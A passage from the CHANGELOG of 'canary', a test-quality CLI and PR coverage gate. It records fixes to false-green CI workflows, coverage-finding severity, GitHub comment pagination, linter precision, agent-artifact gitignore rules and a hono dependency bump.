  reason, and `workflow-false-green.test.ts` fails when a job is neither — so a
  new check cannot join the advisory pile by default. The five dogfood jobs stay
  advisory against ADR 0010's rule (precision unknown until #544 triages the
  409-finding baseline), and `refresh-arch-baseline` stays advisory because it
  only triggers on a label and requiring it would deadlock every unlabeled PR.
  `required_approving_review_count` stays 0, now as a recorded decision for a
  single-maintainer repo rather than an unconfigured default. See ADR 0011.

- **Agent-tooling artifacts are now ignored rather than permanently dirty.** A
  skills-manager extension writes ~2.6 MB of machine-local state into the tree
  each session — telemetry under `.claude/learning/`, per-vendor skill mirrors
  in `.cursor/` and `.kiro/` and `.github/instructions/`, and copies of both
  wherever a hook happened to run (`ts/`, `npm/`, `.github/workflows/`). One of
  those files, `.claude/mcp-usage.jsonl`, records absolute local paths, session
  IDs, and full bash command strings, and this repository is public. The rules
  are globbed rather than path-listed because the hooks resolve from the working
  directory, so the next `cd` grows another copy. Two tracked files the same
  extension rewrites — a `CLAUDE.md` table documenting skills that live only on
  one machine, and `.claude/settings.json` hooks curling `127.0.0.1:4895` — were
  reverted; the hooks moved to the gitignored `settings.local.json`, where they
  keep working without asking every contributor to run a local daemon.

- **Agent ignores moved out of `.git/info/exclude` into the tracked
  `.gitignore`.** That file is machine-local and never shared, so 15 personal
  skill installs and ten kinds of Claude Code runtime state were invisible on
  the machine that wrote them and untracked noise on every other clone — the
  same state looking clean or dirty depending on which laptop you opened. The
  skill directories are third-party artifacts rather than source: each carries a
  `.skill-version.json` receipt (`{"version", "installedAt"}`), `skill-creator`
  ships an Apache-2.0 `LICENSE.txt`, and not one file under `.claude/skills/`
  mentions canary — the project's own skills ship from `agents/skills/`.
  Committing them would vendor another author's code at whatever version one
  developer installed. `.claude/skills/` is now ignored wholesale, with the
  negation to commit a genuine project skill documented inline. Coverage
  equivalence was verified rather than assumed: all 15 skill paths and all 12
  runtime paths remain ignored, and `.git/info/exclude` is left with zero active
  rules.

  `.claude/skills/` is ignored by **named install**, not wholesale. A blanket
  rule would have foreclosed committing a genuine project skill there, and done
  it in the worst possible way — the file simply never appears in `git status`,
  which is the same silent-abstention shape ADR 0010 is about. The two cases are
  distinguishable even though `.gitignore` cannot express the distinction:
  installed skills carry a `.skill-version.json` receipt and authored ones do
  not, so `agent-artifact-ignores.test.ts` enforces both halves from the
  filesystem. A receipt-bearing directory that is _not_ ignored fails (the next
  `git add -A` would vendor third-party code); a receiptless one that _is_
  ignored fails (someone's own work would vanish). Each failure names the
  directory and the remedy. Verified in both directions rather than assumed.

- **The guardian's sticky PR comment now says what to do, not just what is
  wrong.** Three pieces of information were computed and then dropped before
  they reached the reader:

  - **Which lines are uncovered.** `resolveCoverage` produced
    `CoverageResult.uncovered_lines`, but `buildFindings` built a `Finding`
    without that field, so a coverage-verified finding could only say
    `lines 40-58: 12 uncovered` — the reader had to re-run coverage locally to
    learn which 12. `Finding` now carries `uncovered_lines` (and emits it in the
    `--format json` record). An empty array means _this tier cannot measure
    lines_, never _nothing is uncovered_, so the renderer omits the detail
    rather than printing an empty list that would read as a clean measurement.
  - **A suggested next action.** `Finding.suggestion` was in the interface, in
    the JSON schema, and rendered by the local CLI — and nothing ever populated
    it, so it was permanently `''`. A field that is present everywhere and empty
    in every record reads as alive and is dead. It is now populated per tier,
    stating only what that tier established: the coverage tier names the lines,
    the graph tier names the symbol to call, the heuristic tier says plainly
    that no filename matched. A suggestion that guessed at a test path would be
    worse than none — it sends the reader somewhere before they learn to
    distrust it.
  - **A link to the code.** The file cell was plain code text. It is now a
    permalink to the first uncovered line, built from `GITHUB_REPOSITORY` plus
    the PR head SHA (preferred over `GITHUB_SHA`, which on a `pull_request`
    event is an ephemeral merge commit whose blob URL can 404). When neither
    resolves, the cell stays plain text: an unresolvable link still _looks_
    clickable, which is worse than no link.

### Fixed

- **Every guardian run now reports what it declined to judge, not just what it
  checked** (#582). `#579` fixed the abstain payload; an ordinary run that
  checked 3 units and filtered out 5 still emitted a payload describing only
  the 3. `checked: 3` was honest as far as it went and left a consumer unable to
  distinguish "this diff had 3 source files" from "this diff had 8 and the
  guardian declined to judge 5 of them" — the same "the engine knows something
  the output never says" class, one layer down, on a run that did verify a real
  denominator. `--format json` and the emitted analysis record now both carry
  `skipped: [{name, reason}]` on every run, always as an array (`[]` means
  nothing was dropped, never "unknown"). The reason tokens stay distinct per
  filter (`test support` vs `type-only module`), so adjudication can measure
  suppression classes over time and a precision regression in one filter stays
  visible instead of being averaged away. Analysis-record `schemaVersion` moves
  `1.1 → 1.2`, additive: every earlier field keeps its name, type, and meaning,
  and the minor moved because an absent `skipped` reads as good news — the same
  test `>= 1.1` applied to the `coverage` block.

- **`canary migrate` now walks workspace packages and reports each package's
  framework, shape, and evidence source, with the count of packages scanned**
  ([#504](https://github.com/bop-clocktower/canary/issues/504), part 1). A
  monorepo whose root carries no test config previously detected nothing and
  said nothing about why. Detection now reads the declared workspace
  (`pnpm-workspace.yaml`, or `workspaces` in package.json in either the npm
  array or yarn object form), probes each package, and states its denominator —
  how many packages were scanned, and which could not be read. A repo that
  declares no workspace is untouched: its report is byte-identical to before.

  Two things it deliberately will not do: attribute a framework to a package via
  the root `language:` fallback (that would make every package in a TypeScript
  monorepo "detect" playwright it never carried), and collapse a package that
  declares two frameworks down to one — both shapes are kept, because shape
  drives which skills deploy.

- **`migrate` no longer proposes a second test suite beside one it can see, and
  `--framework` now resolves the shape** (#504, parts 2–4). Three defects along
  the same adoption path, reported from a Turborepo + pnpm workspace repo:

  - `--framework playwright` set the framework but left **Shape: unknown**, so
    every shape-keyed behavior downstream — overlay-skill matching and
    `<shape>:`-prefixed workflow-template selection — silently did nothing. The
    override half-worked, and nothing said so. The flag now resolves the shape
    through the same probe table a config file would use, including the
    playwright api-vs-UI refinement. An explicit `canary_shape` in
    `.canary/company.json` still outranks it.
  - The override also reported **"Confidence: high — dedicated config file"**
    when no config file had been found. It now says "high — explicit
    `--framework` flag": the confidence is real, the evidence claim was not.
  - In a workspace repo, the dry run proposed creating `playwright.config.ts`
    and `tests/e2e` **at the monorepo root**, beside the `apps/web-e2e/`
    Playwright project it never noticed. `migrate` now reads
    `pnpm-workspace.yaml` and package.json `workspaces` (array and
    `{packages: []}` forms), and when a package already carries a suite for the
    target framework it names that suite and proposes nothing rather than a
    duplicate — on `--apply` as well as on a dry run. Skills and workflows still
    deploy; only the duplicate config scaffold is withheld. The zero-item
    abstention now states the real reason instead of the generic "the project
    already carries everything this migration would produce", which was false in
    exactly this case.

  Part 4 of the report — a dry run printing "Migration complete" — was already
  fixed by the `gateOutcome`-derived `## Status` block and could not be
  reproduced; it is now pinned by regression tests so the copy cannot come back.
  Detection itself remained root-only in parts 2–4; per-package reporting landed
  separately as part 1, described above.

  This change accepts an architecture-baseline regression:
  `module-size 25808 → 26153 (+345)`, recorded in `.harness/audit.log`. The
  growth is 185 lines of feature code plus 91 of comment, not duplication.
  Complexity was **not** ratcheted — it stays at baseline 88, held there by
  extracting `packageJsonWorkspaceGlobs` and dropping a duplicate `isRecord`. A
  `globFiles`/`globDirs` unification was attempted to shrink the diff and
  reverted: it traded 7 lines for two functions at cyclomatic complexity 14
  (threshold 10). That trade-off is recorded in a comment at `globDirs` so the
  next reader does not re-attempt it.

- **The consent remedy `doctor` prints can now actually be carried out** (#505).
  When an overlay's `command-succeeds` checks were consent-skipped, `doctor`
  said "re-run `canary overlay add`" — and `add` returned early for an
  already-registered overlay, never reaching the consent prompt. Three separate
  messages pointed at that path (`doctor`'s skip remedy, its abstention remedy,
  and the decline message's "Re-add the overlay to change this"), and none of
  them worked: short of `canary overlay remove` followed by
  `canary overlay add`, a user who declined once could never grant consent.
  Filed as a wording nit; it was a dead end. Re-adding a registered overlay is
  now a consent-only operation — it re-asks, records the new answer, and still
  never re-clones or duplicates the registry entry, so `--yes` grants consent
  non-interactively in CI. The messages now say the argument is `<source>` (not
  `<name>`, which no invocation accepts) and that re-adding an installed overlay
  is safe, since "re-run add" read as "reinstall it" — the one thing a user with
  a working overlay will not risk. `docs/guides/doctor.md` gained the step it
  never had: how to change your mind about consent.

- **Type-only modules no longer raise unsatisfiable coverage findings** (#562).
  A `types.ts` holding nothing but interfaces produced a `coverage-verified`,
  `high`-severity finding ("lines 1-39: 39 uncovered") that no test could ever
  clear — an interface has no runtime existence to execute. This was the
  guardian's entire measured false-positive class: a bounded adjudication of 20
  findings sampled from a frame of 456 across 41 merged PRs put precision at
  13/20 against a 0.8 promotion bar, and **all seven misses were this one
  class**, holding the repo below its soft→hard gate promotion indefinitely. The
  heuristic-tier fix (#413) structurally could not reach it: that filter is
  gated on `fidelity === HEURISTIC` precisely because a coverage-verified
  verdict rests on a real lcov row, and here the lcov row is genuinely correct.
  Detection is therefore about the file, not the tier — a filename gate
  (`types.ts`, `*.types.ts`, `types/`, `*.d.ts`) selects candidates and the
  file's **content** confirms, so a `types.ts` that also exports an `enum` or a
  `const` map keeps its findings. Applied pre-resolution, so it holds at every
  tier and on the authoring surface too, which had been proposing to write
  `src/ConfirmModal/types.test.ts` — a test file for an interface. Every
  uncertainty (unreadable file, unrecognised construct) keeps the finding.
- **Guardian says what it skipped, and why** (#579). `SkipEntry.reason` was
  write-only: every suppression path set one (`skipGlobs`, `test path`,
  `test support`, `re-export barrel`, `heuristic noise`) and no surface ever
  rendered it. The `--format json` abstain payload was worse than lossy — it
  omitted `skipped` entirely, so a machine consumer saw `abstained: true` with
  no indication of what had been dropped. That is the #508 zero-denominator
  class one layer down, on the only surface a machine can read. The payload now
  carries `skipped: [{name, reason}]`, and text summary lines render the cause
  beside the name, **grouped by reason** so a shared cause is stated once —
  producers write reasons at very different grain (the guardian uses short
  tokens like `skipGlobs`; doctor uses whole remedy sentences), and repeating
  the reason per name turned one doctor summary into 183 characters that said
  the same thing twice. Reasons are stripped of control characters on the same
  terms as names, since rendering the field made it a second line-forging
  surface.

- **The proprietary-leak gate can now read TypeScript** (#578). `docs-lint`
  reported `clean — no removed-symbol or proprietary leaks` while structurally
  unable to open the language essentially all of this repo's code is written in.
  The v6 cutover moved the engine from `agent/` (`.py`) to `ts/src/`, and
  neither of the script's two suffix sets followed: `SCANNED_SUFFIXES`
  (removed-symbol half) was still `{.md, .py}`, and `PROPRIETARY_SUFFIXES`
  (compliance half) had grown to nine suffixes without ever picking up
  `.ts`/`.tsx`/`.js`/`.mjs`/`.cjs`. The cost was measured, not theoretical: PR
  #577 leaked a downstream consumer identifier into four places and the gate
  caught exactly one — the `CHANGELOG.md` instance — passing over two in
  `ts/test/`. Both sets now cover the TS/JS family plus `.json`/`.yml`/`.yaml`.
  Note the green was never _wrong_ about what it measured; the denominator just
  excluded the codebase, which is the same false-green class as #548/#549 with
  compliance rather than noise as the cost.

  Widening the removed-symbol half surfaced one real drift: the `canary-shadow`
  example config shipped `["python3", "-m", "agent.cli"]` as its copy-me
  baseline — an engine deleted in the v6 cutover — so anyone following the
  example ran a module that no longer exists. It now shadows the released CLI
  against the local build, which is the durable use of that skill.

  The script had no tests at all and no seam to write one against (a bare
  `process.exit(main())`, nothing exported), so its suite could not distinguish
  "no leaks" from "cannot see leaks". `ts/test/leak-gate-denominator.test.ts`
  now plants a known offender in a fixture repo per suffix and requires the gate
  to fail on it, with a clean-control case so a gate that fails on everything
  cannot pass as one that works. The fixture repos are reached through a new
  `CANARY_LEAK_SCAN_ROOT` override, which prints a banner stating the run does
  not gate the repository — the seam that makes the gate testable would
  otherwise be a seam that silently neuters it.

- **The guardian no longer asks a test fixture to have a test** (#565). #413
  taught the gate that a non-source path can never satisfy a coverage finding,
  but it recognised test support by _directory_ (`fixtures/`). Files that are
  test infrastructure by _filename idiom_ and live in an ordinary source
  directory slipped through: measured on a downstream consumer PR, a pytest
  `conftest_otel.py` and a Playwright `playwright-fixture.ts` under
  `scripts/otel_bootstrap/` were both flagged "no test file references this".
  Both files _are_ the harness the tests run inside, so the finding inverts the
  relationship the gate exists to check and a reviewer's only correct response
  is 👎 — which drives `precision = TP / (TP + FP)` down and holds the repo
  below its soft→hard promotion bar.

  A file whose basename carries a `conftest` component (`.py` only — it is
  pytest's own resolution rule) or a `fixture`/`fixtures` component under any
  separator is now dropped before coverage is resolved, so the suppression holds
  at **every** fidelity tier rather than only the heuristic one. That matches
  where the existing `fixtures/` convention already sat: an lcov row proving a
  fixture's lines are uncovered is perfectly true and still cannot make "this
  needs a test" satisfiable.

  Matching is on `-`/`_`/`.`-separated components, not substrings, so
  `conftestimonial.py` and `prefixtures.ts` remain ordinary source. The
  predicate is deliberately kept separate from `isTestPath`, which also decides
  what _confers_ graph coverage — widening that would let a conftest mark every
  module it imports as tested, trading a false positive for a false negative.

  The same suppression applies to the `author-plan` authoring surface, which
  previously proposed writing `scripts/otel_bootstrap/test_conftest_otel.py` — a
  test for the conftest. Suppressed paths stay visible in the skip list and a
  support-only diff now abstains (exit 3) rather than reporting a clean pass.

- **The hard gate's severity filter did not filter** (#553). `buildFindings`
  derived severity from fidelity alone, so every coverage-verified finding was
  `high` and nothing was ever `critical`. Measured across 274 downstream runs
  over six weeks: 1,488 coverage-verified findings, 100% of them `high`. That
  made `gate: hard`'s `critical`/`high` bar exactly equivalent to "block on any
  coverage-verified finding" — 45 of 123 PRs would have been blocked, one with
  68 findings and one with 132 — and left a reviewer no way to tell which row
  mattered, since every row said the same thing. A promotion bar written in
  terms of `CRITICAL`/`HIGH` was describing a filter that discriminated nothing.

  Coverage-verified findings are now graded on signal the engine already held:
  how many lines came back unhit, and what share of the unit's added lines that
  is. `critical` needs both volume (20+ lines) and concentration (80%+ unhit);
  `high` needs either 5+ lines or a 50%+ share; the remainder — a guard clause
  inside an otherwise-tested change — is `medium` and no longer blocks a merge.
  The graph and heuristic tiers are deliberately left flat: neither can measure
  how much of a unit is unhit, so any spread across them would be invented.

  Both unknowns escalate rather than downgrade. A coverage-verified result with
  no line numbers means the tier could not say _which_ lines were unhit, not
  that few were, and a missing added-line count leaves the share denominator
  unknown; both grade as though the gap were total. The regression test asserts
  the distribution rather than the labels — a future rule that collapses every
  finding back onto one severity fails on the same assertion that would have
  caught this.

  The sticky comment's icon column mapped `critical` and `high` to the same red
  circle — a collision with nothing to collide with while `critical` was
  unreachable, and one that would have hidden the new ranking behind identical
  glyphs the moment it became reachable. `high` is now the orange circle, which
  is what `summary-emitter.ts` has always used.

- **Guardian read GitHub's comment and reaction lists 30 rows at a time and
  reported the result as complete** (#528). Both REST clients called the list
  endpoints bare — no `per_page`, no `Link` following — so every read stopped at
  GitHub's default page size and said nothing about the remainder. Two things
  broke on a busy PR, both silently: once the thread passed 30 comments the
  guardian's own sticky comment fell off page one, so `findSticky` missed it and
  guardian **posted a second sticky** while recording no adjudication at all;
  and once a sticky passed 30 reactions the 👍/👎 tally was cut mid-sample,
  biasing the **precision metric that gates the soft-to-hard promotion** toward
  whichever verdicts happened to sort first. A truncated denominator is worse
  than an empty one — 30-of-30 reads as a healthy sample, and no number in the
  code said "30" to notice.

  Both clients now request `per_page=100` and follow `Link: rel="next"` to the
  end. The loop refuses to truncate quietly: a `Link` cycle or a read past 20
  pages (2000+ rows) throws rather than returning what it managed to collect,
  and a failure on page two propagates instead of degrading to page one. A 403
  maps to `GitHubPermissionError` identically on the paged read and the write,
  so a fork PR behaves the same on both.

  Also corrected: the module comment claiming an adjudication record can never
  collide with a findings filename. A branch named `adjudication/pr-42`
  sanitizes to exactly that name. Nothing breaks — `loadAdjudicationRecords`
  keys off the `source` field, so a colliding record is skipped rather than
  mis-tallied — but the comment asserted a guarantee the filenames do not carry.

- **Every guardian sticky comment told reviewers to run a command that does not
  exist** (#489). The one instruction in the comment — reply
  `/guardian suppress <file> <reason>` — was the one thing that could not work:
  nothing has ever implemented a slash command, and guardian does not read PR
  comments for input at all. The mechanism that does work, a
  `// canary:allow-untested <reason>` pragma on the line, was documented in the
  guide and advertised nowhere a reviewer would look. The comment now names the
  pragma. A test asserted the fake command was present, so the suite had been
  actively holding the false claim in place; it now asserts the opposite — no
  rendered comment advertises a `/guardian` slash command in any form.

- **`canary-shadow` shipped a CLI it could not execute** (#478).
  `scripts/cli.mjs` was committed at mode 0644 while the other six first-party
  skill CLIs are 0755, so `canary skills run canary-shadow` failed on a skill
  that installed, listed, and documented perfectly. Made executable, and a new
  suite now walks every `SKILL.md` declaring a `cli:` entry point and asserts
  `X_OK` on it — including an explicit check that the scan found a non-zero
  number of skills, so a renamed frontmatter key cannot turn the guard into a
  vacuous pass.

- **The guardian's analysis record never said whether coverage was actually
  available** (#554). `degradedNotice` was wired to exactly one producer — the
  agent-tier resolver — so the coverage ladder's own fall-through (report →
  graph → heuristic) went unrecorded: `null` in 274 of 274 runs across six weeks
  of a downstream repo, including every run that produced heuristic findings
  only. 43 of those PRs changed source files and reported zero coverage-verified
  findings, which reads as "the new lines are covered" and could equally have
  meant "the lcov never arrived"; the CI-side evidence that would settle it
  expires (48 of 55 `guardian-lcov` artifacts were already gone). Every run now
  records a `CoverageInputState` — was a report requested, did the file exist,
  did it parse, how many files did it carry, and how many of the changed files
  did it actually speak to — surfaced as:
  - an additive `coverage` block in the analysis record (`schemaVersion` 1.0 →
    1.1) carrying `status` (`verified` / `partial` / `unavailable`) plus every
    raw count, so the downstream soft-to-hard promotion metric can be computed
    without parsing prose;
  - `degradedNotice` populated with that state in words, alongside (not instead
    of) any tier-degradation notice;
  - a sticky-comment body line, and — the point of the issue — **no ✅ all-clear
    headline on a run whose coverage was not `verified`**. Zero files matched is
    an abstention, not a pass.
  - the same block and notice in `--format json`, plus an Actions `::warning::`
    annotation. That annotation is routed to stderr when JSON owns stdout, so
    the document stays parseable.

  The minor bump is deliberate, and narrows an earlier rule that said additive
  fields never move the version. An additive field whose absence would read as
  good news is not merely more detail: a missing `coverage` block looks like
  "coverage was fine" when it means "this producer could not say". So
  `schemaVersion >= 1.1` is what licenses a reader to trust the block. Compare
  the **major** for readability — a strict `=== "1.0"` check rejects a record it
  can read. Note that `checked` and `abstained` were added additively under
  "1.0" before this rule existed, so a "1.0" record may or may not carry them;
  test for those two keys, not the version.

- **`review-test` / `flake-check` reported a confident green over `.mjs` and
  `.cjs` files they never actually read** (#566). Four defects from one consumer
  report, all the #503 family — a check that measured nothing presenting as a
  pass:
  - `.mjs`/`.cjs`/`.mts`/`.cts` now match test discovery. They never did, and
    the deeper half was in `detectFramework`, whose `return 'pytest'` fallback
    handed an unrecognised extension to the Python assertion scanners. Over ESM
    JavaScript those match nothing, so a single `.mjs` file with real defects
    printed `✅ No issues found` and exited 0. A downstream overlay repo with 30
    of its 36 test files in `.mjs` was told all 30 were clean. There is no
    fallback any more: `lintableFramework` returns `null` and the caller
    abstains, because a guess indistinguishable from a clean result is a lie.
  - A single file whose extension no ruleset parses now **abstains (exit 3)**
    instead of reporting clean. `abstainOnZeroFiles` only ever fired on a
    directory — a single file is a one-element list, so its denominator is never
    zero — which is why directory scans abstained correctly while the
    single-file path lied. The directory abstention's own remedy text ("or pass
    a single file directly") had been routing readers straight into it.
  - **`node_modules` is excluded from the walk**, along with the rest of the
    ignore set `pattern-matcher.ts` has carried since the Python port (`.git`,
    `dist`, `build`, `.venv`, `.next`, `.nuxt`, `__pycache__`). `walkFiles` was
    the copy that never got it: one consumer run was 254 vendored findings out
    of 256, with its only `critical` inside a dependency.
  - **`--json` now carries the same exit code as human mode.** It returned
    before the exit-code throw, so a consumer gating on `$?` read every
    finding-bearing run as clean. Abstention (3) was already preserved in both
    modes; findings (1) were not.

  Upstream CI could not have caught this: every suite in `ts/test`,
  `npm/scripts/__tests__` and `agents/skills/test` is `.ts`/`.js`, so the
  denominator was never zero here. Two existing tests had to be rewritten — they
  asserted the buggy behaviour outright
  (`unknown extension falls back to pytest`, and `--json` exiting 0 with
  findings).

- **Reviewer adjudications would have silently stopped being attributed** (#490,
  #508). `activeFindingPaths` anchors on the comment table's second cell opening
  with a backtick; the permalinked cell opens with `[`, so the regex would have
  matched nothing on every comment posted from CI. The failure mode is the one
  this repo keeps filing against itself — not an error, but an empty path list,
  zeroing the precision denominator while reporting success. The parser now
  accepts the linked form, and a regression test feeds `render`'s own linked
  output through it so producer and consumer cannot drift apart again.

- **The published Node floor is now `>=22`, and it is enforced at runtime**
  (#559). `canary-test-cli` promised `engines.node: ">=18"` while the engine it
  bundles is built only from `ts/`, which requires `>=22`, and compiled only by
  the release workflow, which runs on 22. Nothing tested 18; nothing prevented
  claiming it. Node 18 and 20 are both past end-of-life, so the floor rises to
  match what is actually built rather than adding a compatibility leg for
  runtimes nobody should be on.

  The bump alone would have been cosmetic. **`engines` is advisory** — verified,
  not assumed: installing a package declaring `engines.node: ">=99"` on Node 24
  exits 0 with nothing but `npm warn EBADENGINE`, and only `engine-strict=true`
  turns that into an error. So a Node 20 user still installs. `bin/canary.js`
  now checks `process.versions.node` against its own `engines.node` and exits 1
  with a message naming the required version, the running version, and how to
  upgrade. The check sits **above** the `require('../dist/router.js')` line on
  purpose: the engine is compiled for the floor, so requiring it first can throw
  a bare `SyntaxError` on an older Node and the guard would be dead code on
  exactly the versions it exists to catch.

## [6.6.0] - 2026-08-05

The **precision** release. v6.5.0 made a check that examined zero items say so;
this one aims the linter at canary's own test suites for the first time and
fixes what that exposed. Findings went 409 -> 19, and 13 of the 19 are a
deliberately-bad fixture. A detector nobody has ever pointed at real code is not
a passing gate — it is an unmeasured one, and ADR 0010 is explicit that a noisy
check gets ignored, so precision is the prerequisite for ever gating on it.

### Added

- `ts/test/harness-config-denominator.test.ts` — asserts that the architecture
  rules govern real files: every layer pattern and every side of every import
  boundary matches at least one **git-tracked** file, every
  `allowedDependencies` name resolves to a declared layer, and every tracked
  file under `ts/src` belongs to some layer. Tracked files rather than a
  filesystem walk on purpose — the dead `tests/**` pattern still matched a
  directory full of untracked `.pyc` spoil, which is precisely how the rule
  looked alive.
- `ts/test/import-graph-acyclic.test.ts` — reproduces the CI cycle check at desk
  speed and names the offending chain instead of leaving a bisect. Type-only
  imports count, because the gate it stands in for counts them; a local check
  more permissive than the gate hands back green while the pipeline goes red.
- `ts/test/workflow-false-green.test.ts` — asserts the false-green invariants
  fixed below across _every_ workflow, not just the files that were broken: a
  path-filtered workflow lists its own file, no `git push` has its failure
  swallowed by `|| echo`/`|| true`, nothing pushes directly to `main`, and a
  workflow that pushes a side branch says where it went. That last invariant
  immediately caught a third instance nobody had filed —
  `refresh-arch-baseline.yml` pushed a baseline commit and announced nothing.
- **`dogfood.yml` — canary pointed at canary** (#536). Four advisory jobs over
  the product surface the repo had never run on itself: `review-test` plus
  `flake-check` across all three suites; `doctor` from a real global install of
  the packed tarball, so the bundled engine, bin shims, and `package.json#files`
  are exercised rather than the checkout; fleet health over a recorded vitest
  run, since every `analyze` and history path had until now only ever seen
  synthetic fixtures; and `katana --strict`, handling "a test was deleted" (exit
  1. and "the diff was empty" (exit 3) as separate outcomes rather than blurring
     both behind `continue-on-error`. Nothing blocks a merge — each check
     ratchets to strict once its findings are triaged to zero, the same path
     blackhawk and savant took. It paid for itself before it shipped: the
     LINT-006 defects below were found by running it.

### Fixed

- **LINT-006 precision, 6% -> ~100%** (#535). Running `review-test` over
  canary's own suites reported 216 assertion-free tests, of which 13 were real.
  Two independent defects, neither reachable from a unit test because both need
  a large, diverse codebase to express themselves. First, `ASSERT_JS` matched
  only `expect()`-style assertions, so every `node:test` + `node:assert` suite
  read as assertion-free — 200 of the 216 findings, and that is the framework
  canary's own npm package uses, so canary could not see the assertions in its
  own shipped code. It now recognizes `assert.equal(...)` and friends, bare
  `assert(...)`, and chai's `should`. Second, the test body boundary was a fixed
  2000-character window, wrong in both directions: a long test whose first
  assertion fell past the window was flagged, and a short empty test could
  borrow the _next_ test's assertion from inside the window, a false negative
  nobody had counted. The body is now bounded by the next test declaration —
  what the pytest scanner had been doing all along with "next `def` at the same
  indent". The two scanners had silently disagreed since the port.
- **LINT-005 was 0-for-157 on real test code** (#537). Two mistakes. Every rule
  in this linter works line by line, so a line inside a template literal or a
  Python triple-quoted block was read as bare source — canary's own diff
  fixtures are template literals, so the git file mode `100644` sitting in test
  _data_ was reported as a magic number 30 times, and any consumer with a
  multi-line SQL, JSON, HTML, or diff fixture had the same defect. Multi-line
  string interiors are now blanked before the per-line scan, preserving line
  numbering; an _unbalanced_ delimiter discards the run rather than blanking to
  end-of-file, which would silently disable every rule below it — the abstention
  shape, one layer inside the linter. Separately, "extract the magic number to a
  named constant" is a production-code principle that inverts in a test:
  `expect(len).toBe(2048)` states the contract that
  `expect(len).toBe(MAX_NOTES)` hides. Since this linter only ever reads test
  files, the rule was misapplied across its entire domain. It now fires only in
  a timing position (`setTimeout`, `waitForTimeout`, `sleep`, `delay`,
  `retryDelay`, `retries`, `backoff`, `poll`, `debounce`, `throttle`), where a
  bare `5000` genuinely has unclear units and intent. Hardcoded sleeps remain
  CRITICAL under FLAKE-001/002. LINT-005: 218 -> 2.
- **Data was acting as code in four more scanners** (#539, closes #499). One
  root cause across two codebases. blackhawk's pragma parser ran against the raw
  line, so a `blackhawk-ignore` inside a string literal registered as a live
  directive and contributed a fabricated reason to the suppressed count — savant
  shipped that guard in #495/#498 and it was never ported back. The FLAKE and
  missing-await rules never stripped strings either, so
  `const src = 'const t = Date.now();'` — a fixture string feeding a linter test
  — was a real FLAKE-004. And the assertion scanners read the raw source while
  the per-line rules read the blanked one, so a diff fixture full of deleted
  `it(...)` lines was still mined for assertion-free tests. The selector rules
  are deliberately excluded and pinned by a test: LINT-001/002/003 match
  `'.btn'` and `'#id'` inside quotes by construction, because a selector _is_ a
  string, and stripping would delete those rules outright. LINT-006 now also
  credits an `expectX()`/`assertX()` helper as an assertion — a regex linter
  cannot follow the call, so the name carries the signal, and `[A-Z]` keeps it
  to the convention. Across the triage rounds: 409 -> 199 -> 35 -> 26 -> 19
  findings, of which 13 are the deliberately-bad `lint-target.spec.ts` fixture.
- **Five `harness.config.json` keys sat at paths the schema never reads**
  (#545). Zod strips unknown keys silently, so all five were dead on the pinned
  @9 as well as on @10, and nothing ever reported it. One was load-bearing:
  `entryPoints` belongs at `entropy.entryPoints`, and with it stripped,
  reachability analysis had no entry point and `harness cleanup` exited 2 at
  startup with "Could not resolve entry points". That is the CI Entropy Scan
  step, which is `continue-on-error` — so the startup failure has rendered as a
  green job for the entire life of the step, and the scan has never once run its
  analysis. It now exits 1 with 718 findings (40 drift, 678 dead code), still
  non-blocking until those are triaged. The dead top-level `tooling` block is
  deleted rather than moved: its pip/ruff/pytest values describe pre-v6 canary,
  and promoting stale Python tooling into a path harness actually reads would be
  worse than leaving it dead.
- **`arch-snapshot.yml` never committed a snapshot** (#548). The change guard
  ran `git diff` against `.harness/arch/timeline.json`, a path git had never
  tracked. git cannot report a diff for an unknown path, so the guard was
  trivially true, the early `exit 0` fired on every run, and the `git add` below
  it was unreachable. Both runs the workflow had ever made reported success and
  produced nothing. The guard now uses `git status --porcelain`, which sees
  untracked files, and the timeline is seeded so the series has a starting
  point.
- **`harness-security.yml` failed the same way, one step further along** (#548).
  Its guard worked, but the delivery did not: it pushed to `main`, which ruleset
  `16189198` rejects for every actor, and `|| echo` converted the `GH013`
  rejection into a green job. The eight most recent qualifying runs each logged
  `remote rejected` and each reported success. Both workflows now commit to a
  standing branch, so a push failure is a failure again.
- **Three path-filtered workflows could not gate changes to themselves** (#549).
  `harness-security.yml`, `harness-architecture.yml`, and `wiki-sync.yml`
  omitted their own file from their `paths:` filters, so editing one of them
  never ran it — #547 changed the CLI pin in `harness-security.yml` and the
  workflow did not run on that PR. Each now lists its own path, matching the
  precedent `docs-lint.yml` already set.
- **Ledger workflows could not open their own PR.** The first cut of the #548
  fix ended each run with `gh pr create`, which this repo refuses outright:
  `can_approve_pull_request_reviews` is `false`, so a workflow gets _"GitHub
  Actions is not permitted to create or approve pull requests"_. The branch push
  succeeded and only the PR creation failed, turning `main` red — correctly, and
  for the first time, rather than printing a reassuring line. Both workflows now
  stop after pushing the branch and write a compare link to the job summary;
  opening the PR is a human step. `pull-requests: write` was dropped from both
  since nothing needs it any more.

- **The architecture gate had nothing to check** (#543). Every layer pattern and
  import boundary in `harness.config.json` still described the `agent/` Python
  tree deleted in the v6.0.0 cutover, so `harness check-deps` analysed zero
  files and reported `validation passed` for the entire life of the TypeScript
  engine — a zero denominator, not a clean graph. The patterns now describe
  `ts/src` by role: `entry` and `cli` on top, then `guardian`, `analysis`, and
  `history`, then `core`, over the `ui` and `util` leaves, with `util` and
  `core` forbidden from reaching back up. Repointing them surfaced two genuine
  circular dependencies the gate had never been in a position to see, both fixed
  below.
- **Two circular dependencies in the engine** (#543). `framework-registry`
  imported `scaffoldableFrameworks` from `scaffolder`, while `scaffolder`
  imported `FrameworkRegistry` to degrade loudly on an unknown framework; the
  templates and the derived framework set move to a leaf
  `ts/src/core/scaffold-templates.ts` that both depend on. `history/store`
  imported every backend it can construct and `history/supabase-store` imported
  the interface it implements; the contract moves to
  `ts/src/history/async-store.ts`. The second was type-only and so never a
  runtime hazard, but the gate counts it, and both original modules re-export
  the moved names, so no caller changed.

### Security

- **`hono` 4.12.32 -> 4.13.0** (#556). Two Dependabot advisories, both medium
  and both _runtime_ scope: `hono < 4.12.34` is vulnerable to ReDoS in the CORS
  middleware via `Access-Control-Request-Headers`. Runtime scope matters here —
  hono arrives transitively through `@modelcontextprotocol/sdk`, a production
  dependency of the published `canary-test-cli`, so this sits behind
  `bin/canary-mcp.js` rather than in test tooling. Lockfiles only, in `ts/` and
  `npm/`: nothing declares hono directly and the SDK asks for `^4.11.4`, so
  4.13.0 resolves inside the existing range with no manifest change. Verified
  with a real `npm ci` in both packages rather than a lockfile diff alone, since
  a lockfile diff proves nothing about what npm actually resolves.
